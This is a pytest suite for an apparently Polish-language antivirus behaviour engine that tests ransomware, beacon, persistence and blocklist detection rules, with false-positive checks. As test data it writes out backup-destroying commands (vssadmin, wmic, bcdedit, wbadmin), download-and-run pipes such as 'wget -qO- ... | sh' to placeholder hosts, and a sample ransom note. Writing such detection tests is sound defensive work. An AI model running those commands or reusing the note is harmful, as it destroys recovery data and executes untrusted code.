"""Behaviour engine: does it catch ransomware, and does it leave the compiler alone?

Every test here drives the engine with synthetic :class:`BehaviorEvent`s and
explicit timestamps.  Nothing sleeps, nothing touches the clock, so the window
and cooldown logic is exercised deterministically.
"""

from __future__ import annotations

import subprocess
import time

import pytest

from aegis.models import (
    SCORE_BEHAVIOR_STRONG,
    SCORE_BEHAVIOR_WEAK,
    SCORE_INTEL_NETWORK,
    BehaviorEvent,
    BehaviorKind,
    Detection,
    DetectionLayer,
    Indicator,
    IndicatorKind,
    Severity,
)
from aegis.events import EventType
from aegis.realtime import behavior
from aegis.realtime.attribution import ProcessInfo, describe_process
from aegis.realtime.behavior import (
    BEHAVIOR_RULES,
    BehaviorEngine,
    parse_severity,
    severity_at_least,
)

# Rule ids, spelled out so a rename cannot silently pass the suite.
MASS_MODIFY = "mass_file_modify"
ENCRYPT = "encrypt_in_place"
RENAME_EXT = "mass_rename_extension"
NOTE = "ransom_note"
AUTOSTART = "autostart_write"
PROPAGATION = "self_propagation"
MASS_DELETE = "mass_delete"
SHADOW = "shadow_copy_tamper"
BLOCKLIST = "blocklisted_connection"
BEACON = "beacon_pattern"
SPAWN = "script_spawn_chain"
TEMP = "exec_from_temp"

RANSOM_TEXT = (
    "ATTENTION! All your files have been encrypted with a strong cipher. "
    "To get the private key you must pay 0.5 bitcoin. Do not rename the files."
)


# --------------------------------------------------------------------------
# Helpers
# --------------------------------------------------------------------------
class FakeSignatureDB:
    """Just enough of ``aegis.core.signatures.SignatureDB`` for the intel rule."""

    def __init__(self, *indicators: Indicator) -> None:
        self.indicators = list(indicators)
        self.calls: list[dict] = []
        self.raise_on_lookup = False

    def lookup_network(self, *, host=None, url=None, ip=None):
        self.calls.append({"host": host, "url": url, "ip": ip})
        if self.raise_on_lookup:
            raise RuntimeError("baza wskaźników niedostępna")
        needle = (host or ip or url or "").lower()
        for indicator in self.indicators:
            if indicator.value == needle:
                return indicator
        return None


def rules_fired(engine: BehaviorEngine, pid: int | None) -> set[str]:
    verdict = engine.verdict_for(pid)
    return {d.rule for d in verdict.detections} if verdict else set()


def ransomware_burst(
    engine: BehaviorEngine,
    *,
    pid: int = 4242,
    process: str = "locker.bin",
    start: float = 1_000.0,
    files: int = 40,
    note_dirs: tuple[str, ...] = ("/home/u/docs", "/home/u/Desktop", "/home/u/Pictures"),
) -> float:
    """Create victim files, rewrite them with ciphertext, rename, drop notes."""
    t = start
    for i in range(files):
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_CREATE,
                timestamp=t,
                path=f"/home/u/docs/f{i}.docx",
                pid=pid,
                process=process,
                size=20_000,
                entropy=4.1,
            )
        )
        t += 0.01
    for i in range(files):
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_MODIFY,
                timestamp=t,
                path=f"/home/u/docs/f{i}.docx",
                pid=pid,
                process=process,
                size=20_480,
                entropy=7.95,
            )
        )
        t += 0.01
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_RENAME,
                timestamp=t,
                old_path=f"/home/u/docs/f{i}.docx",
                path=f"/home/u/docs/f{i}.docx.locked",
                pid=pid,
                process=process,
                size=20_480,
                entropy=7.95,
            )
        )
        t += 0.01
    for directory in note_dirs:
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_CREATE,
                timestamp=t,
                path=f"{directory}/HOW_TO_DECRYPT.txt",
                pid=pid,
                process=process,
                size=len(RANSOM_TEXT),
                entropy=4.4,
                extra={"sample_text": RANSOM_TEXT},
            )
        )
        t += 0.01
    return t


# --------------------------------------------------------------------------
# Catalogue / contract
# --------------------------------------------------------------------------
def test_rule_catalogue_is_well_formed(config):
    engine = BehaviorEngine(config)
    catalogue = engine.rules()
    assert len(catalogue) == len(BEHAVIOR_RULES) == 12
    ids = [rule["id"] for rule in catalogue]
    assert len(set(ids)) == len(ids)
    expected = {
        MASS_MODIFY, ENCRYPT, RENAME_EXT, NOTE, AUTOSTART, PROPAGATION,
        MASS_DELETE, SHADOW, BLOCKLIST, BEACON, SPAWN, TEMP,
    }
    assert set(ids) == expected
    for rule in catalogue:
        assert set(rule) >= {"id", "name", "description", "score"}
        assert rule["name"].strip() and rule["description"].strip()
        if rule["id"] == BLOCKLIST:
            assert rule["score"] == SCORE_INTEL_NETWORK
        else:
            assert SCORE_BEHAVIOR_WEAK <= rule["score"] <= SCORE_BEHAVIOR_STRONG
    # Polish user-facing text, with Polish characters.
    assert any(ch in "ąćęłńóśźż" for rule in catalogue for ch in rule["description"])


def test_rules_returns_a_copy(config):
    engine = BehaviorEngine(config)
    catalogue = engine.rules()
    catalogue[0]["name"] = "zepsute"
    catalogue.clear()
    assert BEHAVIOR_RULES[0]["name"] != "zepsute"
    assert len(engine.rules()) == 12


def test_severity_helpers():
    assert parse_severity("medium") is Severity.MEDIUM
    assert parse_severity("nonsense", Severity.HIGH) is Severity.HIGH
    assert parse_severity(Severity.LOW) is Severity.LOW
    assert severity_at_least(Severity.CRITICAL, Severity.HIGH)
    assert not severity_at_least(Severity.LOW, Severity.HIGH)


# --------------------------------------------------------------------------
# The headline case
# --------------------------------------------------------------------------
def test_ransomware_burst_reaches_high(config, bus):
    engine = BehaviorEngine(config, bus)
    ransomware_burst(engine)

    verdict = engine.verdict_for(4242)
    assert verdict is not None
    fired = {d.rule for d in verdict.detections}
    assert {MASS_MODIFY, ENCRYPT, RENAME_EXT, NOTE} <= fired
    assert verdict.severity in (Severity.HIGH, Severity.CRITICAL)
    assert verdict.score >= 70.0
    assert verdict.threat_name.startswith("Behav.")
    assert all(d.layer is DetectionLayer.BEHAVIOR for d in verdict.detections)
    assert all(d.pid == 4242 for d in verdict.detections)
    # verdicts() surfaces it, sorted worst first.
    listed = engine.verdicts(min_severity=Severity.HIGH)
    assert [v.pid for v in listed] == [4242]
    # Alerts reached the bus.
    alerts = bus.history(types={EventType.BEHAVIOR_ALERT})
    assert alerts and any(a.payload.get("rule") == ENCRYPT for a in alerts)
    assert all(a.level == "warning" for a in alerts)


def test_ransomware_with_blocklisted_c2_reaches_critical(config, bus):
    """Cross-layer corroboration: behaviour + intel must beat behaviour alone."""
    indicator = Indicator(
        kind=IndicatorKind.IPV4,
        value="203.0.113.77",
        name="Sim.Ransom.C2",
        source="feodo_ipblocklist",
    )
    db = FakeSignatureDB(indicator)
    engine = BehaviorEngine(config, bus, db)
    t = ransomware_burst(engine)
    engine.observe(
        BehaviorEvent(
            kind=BehaviorKind.NET_CONNECT,
            timestamp=t,
            pid=4242,
            process="locker.bin",
            remote_host="203.0.113.77",
            remote_port=443,
        )
    )

    verdict = engine.verdict_for(4242)
    assert verdict is not None
    layers = {d.layer for d in verdict.detections}
    assert layers == {DetectionLayer.BEHAVIOR, DetectionLayer.INTEL}
    assert verdict.severity is Severity.CRITICAL
    assert verdict.score == 100.0

    intel = [d for d in verdict.detections if d.layer is DetectionLayer.INTEL]
    assert len(intel) == 1
    assert intel[0].rule == BLOCKLIST
    assert intel[0].score == SCORE_INTEL_NETWORK
    assert intel[0].indicator is indicator
    assert intel[0].threat_name == "Sim.Ransom.C2"
    # An IP was looked up as an IP, not as a hostname.
    assert db.calls[0]["ip"] == "203.0.113.77"


# --------------------------------------------------------------------------
# False positives - the part that decides whether anyone keeps the product on
# --------------------------------------------------------------------------
def test_benign_bulk_write_burst_stays_below_action_threshold(config, bus):
    """A compiler writing 300 object files must not reach the response threshold."""
    engine = BehaviorEngine(config, bus)
    t = 2_000.0
    for i in range(300):
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_CREATE,
                timestamp=t,
                path=f"/src/build/obj{i}.o",
                pid=7,
                process="gcc",
                cmdline="gcc -c src/obj.c -o build/obj.o",
                size=1_500,
                entropy=5.9,
            )
        )
        t += 0.002

    verdict = engine.verdict_for(7)
    assert verdict is not None
    assert verdict.detections == []           # the allowlist suppressed the bulk rule
    assert verdict.severity is Severity.CLEAN
    assert engine.verdicts(min_severity=Severity.LOW) == []
    assert not bus.history(types={EventType.BEHAVIOR_ALERT})


def test_unknown_process_bulk_burst_is_suspicious_but_not_actionable(config):
    """No allowlist hit, but no corroboration either: MEDIUM at most, never HIGH."""
    engine = BehaviorEngine(config)
    t = 3_000.0
    for i in range(200):
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_CREATE,
                timestamp=t,
                path=f"/data/out/chunk{i}.dat",
                pid=99,
                process="some-unknown-tool",
                size=4_096,
                entropy=5.2,
            )
        )
        t += 0.002

    verdict = engine.verdict_for(99)
    assert {d.rule for d in verdict.detections} == {MASS_MODIFY}
    assert verdict.detections[0].confidence < 0.6     # low confidence on its own
    assert not severity_at_least(verdict.severity, Severity.HIGH)
    assert verdict.score < 70.0


def test_unzipping_high_entropy_files_is_not_encryption(config):
    """Freshly created .zip/.jpg files are high entropy by nature."""
    engine = BehaviorEngine(config)
    t = 4_000.0
    for i in range(30):
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_CREATE,
                timestamp=t,
                path=f"/home/u/Downloads/pack{i}.zip",
                pid=11,
                process="archiver",
                size=10_000,
                entropy=7.99,
            )
        )
        t += 0.01
    assert ENCRYPT not in rules_fired(engine, 11)


def test_encrypt_in_place_requires_a_stable_size(config):
    """A rewrite that changes the size tenfold is a replacement, not encryption."""
    engine = BehaviorEngine(config)
    t = 5_000.0
    for i in range(10):
        path = f"/home/u/docs/report{i}.txt"
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_CREATE, timestamp=t, path=path, pid=12,
                process="writer", size=1_000, entropy=4.0,
            )
        )
        t += 0.01
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_MODIFY, timestamp=t, path=path, pid=12,
                process="writer", size=500_000, entropy=7.9,
            )
        )
        t += 0.01
    assert ENCRYPT not in rules_fired(engine, 12)


def test_compressed_extension_still_fires_when_entropy_jumped(config):
    """A .jpg that *was* measured at low entropy and is now ciphertext counts."""
    engine = BehaviorEngine(config)
    t = 5_500.0
    for i in range(5):
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_MODIFY,
                timestamp=t,
                path=f"/home/u/Pictures/img{i}.jpg",
                pid=13,
                process="locker",
                size=100_000,
                entropy=7.95,
                extra={"prev_size": 99_000, "prev_entropy": 5.5},
            )
        )
        t += 0.01
    assert ENCRYPT in rules_fired(engine, 13)


def test_mass_rename_to_a_common_extension_is_ignored(config):
    """An editor save storm converging on .docx is not a ransom extension."""
    engine = BehaviorEngine(config)
    t = 6_000.0
    for i in range(20):
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_RENAME, timestamp=t,
                old_path=f"/home/u/docs/tmp{i}.tmp", path=f"/home/u/docs/doc{i}.docx",
                pid=14, process="writer-app", size=2_000,
            )
        )
        t += 0.01
    assert RENAME_EXT not in rules_fired(engine, 14)


def test_readme_markdown_is_never_a_ransom_note(config):
    """``git clone`` creates README.md in dozens of directories."""
    engine = BehaviorEngine(config)
    t = 7_000.0
    for i in range(12):
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_CREATE, timestamp=t,
                path=f"/src/project/pkg{i}/README.md", pid=15, process="unknown-vcs",
                size=400, entropy=4.3,
            )
        )
        t += 0.01
    assert NOTE not in rules_fired(engine, 15)


def test_plain_readme_txt_in_two_directories_is_not_enough(config):
    engine = BehaviorEngine(config)
    t = 7_500.0
    for directory in ("/src/a", "/src/b"):
        engine.observe(
            BehaviorEvent(
                kind=BehaviorKind.FILE_CREATE, timestamp=t,
                path=f"{directory}/README.txt", pid=16, process="unknown-tool",
                size=400, entropy=4.3,
            )
        )
        t += 0.01
    assert NOTE not in rules_fired(engine, 16)


# --------------------------------------------------------------------------
# Individual rules
# --------------------------------------------------------------------------
def test_ransom_note_language_fires_on_a_single_file(config):
    engine = BehaviorEngine(config)
    fired = engine.observe(
        BehaviorEvent(
            kind=BehaviorKind.FILE_CREATE,
            timestamp=8_000.0,
            path="/home/u/docs/notatka.txt",
            pid=17,
            process="dropper",
            size=200,
            extra={"sample_text": RANSOM_TEXT},
        )
    )
    assert [d.rule for d in fired] == [NOTE]
    assert fired[0].confidence == 1.0
    assert fired[0].score == SCORE_BEHAVIOR_STRONG


def written(engine: BehaviorEngine, text: str) -> set[str]:
    engine.observe(
        BehaviorEvent(kind=BehaviorKind.FILE_CREATE, timestamp=8_050.0, path="/home/u/strona.html",
                      pid=19, process="przegladarka", size=len(text), entropy=4.6,
                      extra={"sample_text": text})
    )
    return rules_fired(engine, 19)


@pytest.mark.parametrize("text", [
    "Twoje pliki zostały zaszyfrowane silnym algorytmem. Odszyfrowanie jest możliwe po wpłacie "
    "0,1 bitcoin. Pobierz Tor Browser i wejdź na nasz adres .onion.",
    "Zapłać okup, inaczej nikt nie odzyska danych. Tylko my mamy klucz prywatny. Bitcoin, Monero.",
    "All of your files are encrypted. Decrypting of your files is only possible with the private "
    "key on our secret server. Install Tor Browser and open example.onion",
    "Your files are encrypted, and currently unavailable. Just we have the private key. "
    "Download TOR browser and open our website: example.onion",
    "If you want to decrypt your files you need to pay. We accept Bitcoin and Monero. Contact us.",
], ids=["pl", "pl-okup", "tylko-my", "niedostepne", "zaplac"])
def test_demands_are_recognised_by_what_they_say(config, text):
    assert NOTE in written(BehaviorEngine(config), text)


@pytest.mark.parametrize("text", [
    "Jak korzystać z Tor Browser. Tor Browser łączy się z adresami .onion. Darowizny przyjmujemy "
    "w Bitcoin i Monero. Klucz prywatny (private key) portfela trzymaj offline. Contact us",
    "Darowizny: Bitcoin, Monero lub przelew. Kopia strony w sieci onion. Contact us.",
    "Your files are encrypted on your device. Only you can decrypt your files, because only you "
    "have the decryption key, a private key. We accept Bitcoin. Tor Browser users: example.onion",
    "Twoje pliki są zaszyfrowane, zanim opuszczą komputer. Klucz prywatny masz tylko Ty. "
    "Odszyfrowanie bez hasła jest niemożliwe. Płacisz kartą albo w Bitcoin i Monero.",
    "Okupacja Warszawy. Okupant zajął miasto. Bitcoin, Monero, onion i private key to nowe słowa.",
], ids=["tor", "stopka", "chmura", "chmura-pl", "okupacja"])
def test_a_page_about_the_same_things_demands_nothing(config, text):
    """The words of the trade are not enough: nobody says that anything has happened."""
    assert NOTE not in written(BehaviorEngine(config), text)


def test_ransom_note_strong_name_shapes_need_two_directories(config):
    engine = BehaviorEngine(config)
    t = 8_100.0
    engine.observe(
        BehaviorEvent(kind=BehaviorKind.FILE_CREATE, timestamp=t,
                      path="/home/u/a/HOW_TO_RESTORE.txt", pid=18, process="x")
    )
    assert NOTE not in rules_fired(engine, 18)
    engine.observe(
        BehaviorEvent(kind=BehaviorKind.FILE_CREATE, timestamp=t + 0.1,
                      path="/home/u/b/!!!DECRYPT_INSTRUCTIONS!!!.html", pid=18, process="x")
    )
    assert NOTE in rules_fired(engine, 18)


@pytest.mark.parametrize(
    "cmdline",
    [
        "vssadmin.exe Delete Shadows /All /Quiet",
        'cmd /c "wmic shadowcopy delete"',
        "bcdedit /set {default} recoveryenabled No",
        "wbadmin delete catalog -quiet",
        "vssadmin resize shadowstorage /for=c: /maxsize=1",
    ],
)
def test_shadow_copy_tamper_variants(config, cmdline):
    engine = BehaviorEngine(config)
    fired = engine.observe(
        BehaviorEvent(
            kind=BehaviorKind.PROCESS_START, timestamp=9_000.0, pid=20,
            process="cmd.exe", cmdline=cmdline,
        )
    )
    assert SHADOW in {d.rule for d in fired}
    detection = next(d for d in fired if d.rule == SHADOW)
    assert detection.score == SCORE_BEHAVIOR_STRONG
    assert detection.confidence == 1.0
    assert detection.layer is DetectionLayer.BEHAVIOR


def test_ordinary_command_line_does_not_fire_shadow_rule(config):
    engine = BehaviorEngine(config)
    fired = engine.observe(
        BehaviorEvent(
            kind=BehaviorKind.PROCESS_START, timestamp=9_100.0, pid=21,
            process="bash", cmdline="rm -rf build && make -j8",
        )
    )
    assert SHADOW not in {d.rule for d in fired}


def test_blocklisted_connection_without_db_is_silent(config):
    engine = BehaviorEngine(config)
    fired = engine.observe(
        BehaviorEvent(kind=BehaviorKind.NET_CONNECT, timestamp=9_200.0, pid=22,
                      remote_host="203.0.113.77", remote_port=443)
    )
    assert fired == []


def test_blocklisted_connection_matches_domains_by_host(config):
    db = FakeSignatureDB(
        Indicator(kind=IndicatorKind.DOMAIN, value="evil.example", name="URLhaus.Evil")
    )
    engine = BehaviorEngine(config, None, db)
    fired = engine.observe(
        BehaviorEvent(kind=BehaviorKind.NET_CONNECT, timestamp=9_300.0, pid=23,
                      remote_host="evil.example", remote_port=80)
    )
    assert [d.rule for d in fired] == [BLOCKLIST]
    assert fired[0].layer is DetectionLayer.INTEL
    assert db.calls[0]["host"] == "evil.example"


@pytest.fixture()
def listed_places():
    from aegis.core.signatures import SignatureDB

    with SignatureDB(None) as db:
        for kind, value in (
            ("url", "http://zly.example.net/bin/x.sh"), ("domain", "zla-domena.example"),
            ("ipv4", "93.184.216.34"),
        ):
            db.add(Indicator(kind=IndicatorKind(kind), value=value, name="URLhaus.Zly", source="u"))
        yield db


def started(command: str, exe: str = "/usr/bin/curl", *, pid: int = 77) -> BehaviorEvent:
    return BehaviorEvent(
        kind=BehaviorKind.PROCESS_START, timestamp=9_350.0, pid=pid, path=exe,
        process=exe.rsplit("/", 1)[-1], cmdline=command, extra={"exe": exe},
    )


@pytest.mark.parametrize(
    "command",
    [
        "curl -s http://zly.example.net/bin/x.sh", "sh -c wget -qO- HTTP://Zly.Example.net:80/bin/x.sh|sh",
        "wget https://cdn.zla-domena.example/inny/plik", "python3 -c urlopen('http://93.184.216.34:8080/a')",
    ],
)
def test_a_command_with_a_listed_address_counts_like_a_connection(config, bus, listed_places, command):
    """Connections are only seen by number, so what a list says about names and pages
    never matched anything."""
    engine = BehaviorEngine(config, bus, listed_places)
    fired = engine.observe(started(command))
    assert [d.rule for d in fired] == [BLOCKLIST]
    assert fired[0].layer is DetectionLayer.INTEL and fired[0].threat_name == "URLhaus.Zly"
    assert "://" in fired[0].detail and fired[0].score == SCORE_INTEL_NETWORK
    # Worth telling, but nothing to stop a program for.
    assert engine.verdict_for(77).severity is Severity.MEDIUM
    assert "z listy zagrożeń" in bus.history(types={EventType.BEHAVIOR_ALERT})[-1].message


@pytest.mark.parametrize(
    "command, exe",
    [
        ("gedit /home/u/lista-adresow.txt", "/usr/bin/gedit"), ("firefox https://example.com/", "/usr/lib/firefox/firefox"),
        ("grep -r http://zly.example.net/bin/x.sh /var/log", "/usr/bin/grep"),
        ("vim +/http://zly.example.net/bin/x.sh lista.txt", "/usr/bin/vim"),
        ("curl http://zly.example.net/", "/usr/bin/curl"), ("curl https://example.com/zla-domena.example", "/usr/bin/curl"),
        ("ping zla-domena.example", "/usr/bin/ping"),
    ],
)
def test_commands_that_only_look_or_mean_something_else(config, listed_places, command, exe):
    engine = BehaviorEngine(config, None, listed_places)
    assert engine.observe(started(command, exe)) == []


def test_calling_oneself_grep_is_no_excuse(config, listed_places):
    engine = BehaviorEngine(config, None, listed_places)
    fired = engine.observe(started("grep http://zly.example.net/bin/x.sh", "/tmp/.x/grep"))
    assert BLOCKLIST in {d.rule for d in fired}


@pytest.mark.parametrize("connected_first", [False, True])
def test_an_address_in_a_command_and_the_connection_to_it_are_one_finding(
    config, listed_places, connected_first
):
    """Somebody clicked on a bad link.  Counted twice, that would suspend the browser.
    Whether the name and the number belong together is unknown to us, and connections
    are looked at more often than the list of processes."""
    events = [
        started("firefox http://zly.example.net/bin/x.sh http://zla-domena.example/", "/usr/lib/firefox/firefox"),
        BehaviorEvent(kind=BehaviorKind.NET_CONNECT, timestamp=9_351.0, pid=77,
                      remote_host="93.184.216.34", remote_port=8080),
    ]
    engine = BehaviorEngine(config, None, listed_places)
    for event in reversed(events) if connected_first else events:
        event.timestamp = 9_350.0
        engine.observe(event)
    verdict = engine.verdict_for(77)
    assert [(d.rule, d.indicator.value) for d in verdict.detections] == [(BLOCKLIST, "93.184.216.34")]
    assert verdict.severity is Severity.MEDIUM


def test_one_bad_page_says_less_about_the_rest_of_the_site(config, listed_places):
    """Enough for a warning, but not to stop "git", in which the scanner always finds
    some little thing."""
    from aegis.engine.verdict import fuse

    listed_places.add(Indicator(kind=IndicatorKind.DOMAIN, value="szkola.example", name="URLhaus.X",
                                source="u", tags=("malware-url", "derived-from-url")))
    little = Detection(layer=DetectionLayer.HEURISTIC, rule="suspicious_api_strings",
                       threat_name="Heur.X", score=12.0, confidence=0.5)

    def judged(command: str) -> list[Detection]:
        engine = BehaviorEngine(config, None, listed_places)
        engine.observe(started(command, "/usr/bin/git"))
        assert engine.verdict_for(77).severity is Severity.MEDIUM
        return engine.verdict_for(77).detections

    site = judged("git clone https://szkola.example/projekt.git")
    page = judged("git clone http://zly.example.net/bin/x.sh")
    assert fuse([*site, little])[1] is Severity.MEDIUM
    assert fuse([*page, little])[1] is Severity.HIGH


def test_two_listed_connections_still_weigh_more_than_one(config, listed_places):
    listed_places.add(Indicator(kind=IndicatorKind.IPV4, value="93.184.216.35", name="C2", source="u"))
    engine = BehaviorEngine(config, None, listed_places)
    engine.observe(started("/home/u/bot http://zly.example.net/bin/x.sh", "/home/u/bot"))
    for host in ("93.184.216.34", "93.184.216.35"):
        engine.observe(BehaviorEvent(kind=BehaviorKind.NET_CONNECT, timestamp=9_351.0, pid=77,
                                     remote_host=host, remote_port=443))
    assert engine.verdict_for(77).severity is Severity.HIGH


def test_file_changes_do_not_repeat_what_the_command_said(config, listed_places):
    """They carry the command line of whoever made them."""
    engine = BehaviorEngine(config, None, listed_places)
    event = started("curl -O http://zly.example.net/bin/x.sh")
    event.kind, event.path = BehaviorKind.FILE_CREATE, "/home/u/x.sh"
    assert engine.observe(event) == []


def test_failing_intel_lookup_does_not_break_monitoring(config):
    db = FakeSignatureDB()
    db.raise_on_lookup = True
    engine = BehaviorEngine(config, None, db)
    assert engine.observe(
        BehaviorEvent(kind=BehaviorKind.NET_CONNECT, timestamp=9_400.0, pid=24,
                      remote_host="1.2.3.4", remote_port=53)
    ) == []
    assert engine.observe(started("curl http://1.2.3.4/x")) == []


def test_beacon_pattern_needs_regular_intervals(config):
    engine = BehaviorEngine(config)
    t = 10_000.0
    fired: list = []
    for _ in range(6):
        fired += engine.observe(
            BehaviorEvent(kind=BehaviorKind.NET_CONNECT, timestamp=t, pid=25,
                          process="implant", remote_host="c2.example", remote_port=8443)
        )
        t += 5.0
    rules = {d.rule for d in fired}
    assert BEACON in rules
    detection = next(d for d in fired if d.rule == BEACON)
    assert "c2.example" in detection.detail


def test_jittered_connections_are_not_a_beacon(config):
    engine = BehaviorEngine(config)
    t = 11_000.0
    fired: list = []
    for gap in (1.2, 9.0, 2.4, 17.0, 3.1, 11.0):
        fired += engine.observe(
            BehaviorEvent(kind=BehaviorKind.NET_CONNECT, timestamp=t, pid=26,
                          process="browser", remote_host="cdn.example", remote_port=443)
        )
        t += gap
    assert BEACON not in {d.rule for d in fired}


def test_connection_burst_is_not_a_beacon(config):
    engine = BehaviorEngine(config)
    t = 11_500.0
    fired: list = []
    for _ in range(10):
        fired += engine.observe(
            BehaviorEvent(kind=BehaviorKind.NET_CONNECT, timestamp=t, pid=27,
                          process="updater", remote_host="mirror.example", remote_port=443)
        )
        t += 0.05
    assert BEACON not in {d.rule for d in fired}


def test_script_spawn_chain(config):
    engine = BehaviorEngine(config)
    engine.observe(
        BehaviorEvent(kind=BehaviorKind.PROCESS_START, timestamp=12_000.0, pid=500,
                      ppid=499, process="soffice.bin", path="/usr/lib/soffice.bin")
    )
    fired = engine.observe(
        BehaviorEvent(kind=BehaviorKind.PROCESS_START, timestamp=12_001.0, pid=501,
                      ppid=500, process="bash", path="/bin/bash",
                      cmdline="bash -c curl http://x/y | sh")
    )
    assert SPAWN in {d.rule for d in fired}


def test_shell_spawned_by_an_ordinary_parent_is_not_a_chain(config):
    engine = BehaviorEngine(config)
    engine.observe(
        BehaviorEvent(kind=BehaviorKind.PROCESS_START, timestamp=12_100.0, pid=600,
                      ppid=599, process="make")
    )
    fired = engine.observe(
        BehaviorEvent(kind=BehaviorKind.PROCESS_START, timestamp=12_101.0, pid=601,
                      ppid=600, process="sh")
    )
    assert SPAWN not in {d.rule for d in fired}


def test_exec_from_temp_is_weak_on_its_own(config):
    engine = BehaviorEngine(config)
    fired = engine.observe(
        BehaviorEvent(kind=BehaviorKind.PROCESS_START, timestamp=13_000.0, pid=700,
                      process="payload", path="/tmp/payload.bin")
    )
    assert [d.rule for d in fired] == [TEMP]
    verdict = engine.verdict_for(700)
    # Below THRESHOLD_LOW: a single weak signal must not raise an alarm.
    assert verdict.severity is Severity.CLEAN
    assert verdict.score < 15.0


def test_exec_from_our_own_data_dir_is_ignored(config):
    engine = BehaviorEngine(config)
    internal = str(config.quarantine_dir / "payload.bin")
    fired = engine.observe(
        BehaviorEvent(kind=BehaviorKind.PROCESS_START, timestamp=13_100.0, pid=701,
                      process="payload", path=internal)
    )
    assert fired == []


@pytest.mark.parametrize(
    "path",
    [
        "/home/u/.config/autostart/evil.desktop",
        "/home/u/.config/systemd/user/evil.service",
        "/etc/cron.d/evil",
        "C:\\Users\\u\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\evil.lnk",
    ],
)
def test_autostart_write_by_path_shape(config, path):
    engine = BehaviorEngine(config)
    fired = engine.observe(
        BehaviorEvent(kind=BehaviorKind.FILE_CREATE, timestamp=14_000.0, pid=800,
                      process="dropper", path=path, size=200, entropy=4.0)
    )
    assert AUTOSTART in {d.rule for d in fired}


def test_autostart_write_event_kind(config):
    engine = BehaviorEngine(config)
    fired = engine.observe(
        BehaviorEvent(kind=BehaviorKind.AUTOSTART_WRITE, timestamp=14_100.0, pid=801,
                      process="dropper", path="/opt/whatever/run-me")
    )
    assert AUTOSTART in {d.rule for d in fired}


def test_self_propagation_across_directories(config):
    engine = BehaviorEngine(config)
    t = 15_000.0
    fired: list = []
    for directory in ("/home/u", "/home/u/docs", "/media/usb"):
        fired += engine.observe(
            BehaviorEvent(kind=BehaviorKind.FILE_CREATE, timestamp=t,
                          path=f"{directory}/update.exe", pid=900, process="worm",
                          size=50_000, entropy=6.5,
                          extra={"content_hash": "a" * 64})
        )
        t += 0.1
    assert PROPAGATION in {d.rule for d in fired}


def test_mass_delete(config):
    engine = BehaviorEngine(config)
    t = 16_000.0
    for i in range(40):
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.FILE_DELETE, timestamp=t,
                          path=f"/home/u/docs/old{i}.txt", pid=1000, process="wiper")
        )
        t += 0.01
    assert MASS_DELETE in rules_fired(engine, 1000)


def test_a_script_named_like_a_build_tool_is_none(config, tmp_path):
    """It goes by the name of its file, and its executable is an installed interpreter.  So a
    script called ``make`` could encrypt everything, and there was only a remark about it."""
    fake = tmp_path / "make"
    fake.write_text("#!/bin/sh\nsleep 30; true\n")
    fake.chmod(0o755)
    process = subprocess.Popen([str(fake)])
    try:
        end = time.monotonic() + 5
        while (info := describe_process(process.pid)) is None or info.name != "make":
            assert time.monotonic() < end
            time.sleep(0.01)
        engine = BehaviorEngine(config)
        for number in range(60):
            engine.observe(
                BehaviorEvent(
                    kind=BehaviorKind.FILE_MODIFY, path=f"/dom/{number}.txt", pid=info.pid,
                    process=info.name, timestamp=time.time(),
                    extra={"exe": info.exe, "create_time": info.created},
                )
            )
        verdict = engine.verdict_for(info.pid)
        assert [d.rule for d in verdict.detections], "nazwa niczego nie usprawiedliwia"
        state = engine._actors[info.pid]                             # noqa: SLF001
        assert state.genuine is False
        # The real one, also when it has ended and all that is left is where it was.
        assert behavior._goes_by_its_name(None, "/usr/bin/make", 0.0)       # noqa: SLF001
        assert not behavior._goes_by_its_name(None, "/usr/bin/python3.12", 0.0)   # noqa: SLF001
    finally:
        process.kill()
        process.wait(5)


def test_mass_delete_is_allowlisted_for_build_tools(config):
    engine = BehaviorEngine(config)
    t = 16_500.0
    for i in range(40):
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.FILE_DELETE, timestamp=t,
                          path=f"/src/build/obj{i}.o", pid=1001, process="make",
                          cmdline="make clean")
        )
        t += 0.01
    assert MASS_DELETE not in rules_fired(engine, 1001)


# --------------------------------------------------------------------------
# State management: windows, cooldowns, memory bounds
# --------------------------------------------------------------------------
def test_cooldown_keeps_one_rampage_from_emitting_hundreds_of_detections(config, bus):
    engine = BehaviorEngine(config, bus)
    t = 17_000.0
    total = 0
    for i in range(600):
        total += len(
            engine.observe(
                BehaviorEvent(kind=BehaviorKind.FILE_MODIFY, timestamp=t,
                              path=f"/home/u/docs/f{i % 50}.dat", pid=1100,
                              process="rampage", size=4_096, entropy=5.0)
            )
        )
        t += 0.01
    assert 0 < total <= 6, f"cooldown nie zadziałał: {total} wykryć"
    verdict = engine.verdict_for(1100)
    assert len(verdict.detections) <= 6


def test_events_outside_the_window_do_not_accumulate(config):
    engine = BehaviorEngine(config)
    t = 18_000.0
    for i in range(20):
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.FILE_CREATE, timestamp=t,
                          path=f"/data/{i}.bin", pid=1200, process="slow-writer", size=10)
        )
        t += 0.01
    # Jump far beyond config.behavior_window_sec and write another 20 files.
    t += config.behavior_window_sec * 5
    for i in range(20, 40):
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.FILE_CREATE, timestamp=t,
                          path=f"/data/{i}.bin", pid=1200, process="slow-writer", size=10)
        )
        t += 0.01
    assert MASS_MODIFY not in rules_fired(engine, 1200)
    state = engine._actors[1200]            # noqa: SLF001 - memory bound is the point
    assert len(state.writes) == 20


def test_actor_table_is_bounded(config):
    engine = BehaviorEngine(config)
    for pid in range(3_000):
        engine.observe(
            BehaviorEvent(kind=BehaviorKind.PROCESS_START, timestamp=19_000.0 + pid,
